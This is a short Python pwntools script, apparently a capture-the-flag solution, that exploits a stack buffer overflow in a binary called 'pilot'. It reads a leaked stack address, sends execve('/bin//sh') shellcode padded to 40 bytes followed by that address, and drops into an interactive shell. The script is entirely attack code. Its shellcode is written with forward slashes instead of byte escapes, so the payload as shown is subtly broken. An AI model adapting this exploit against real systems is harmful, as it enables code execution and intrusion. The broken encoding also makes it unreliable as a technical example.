from pwn import *

r = process("./pilot")
r.recvuntil("Location:")

address = r.recvuntil('\n')[:-1]
text = "/x31/xC0/x50/x48/xbf/x2f/x62/x69/x6e/x2f/x2f/x73/x68/x57/xb0/x3b/x48/x89/xe7/x31/xf6/x31/xd2/x0f/x05"
super_evil_text = text + '0'*(40-len(text)) + p64(int(address,16))

r.send(super_evil_text)
r.interactive()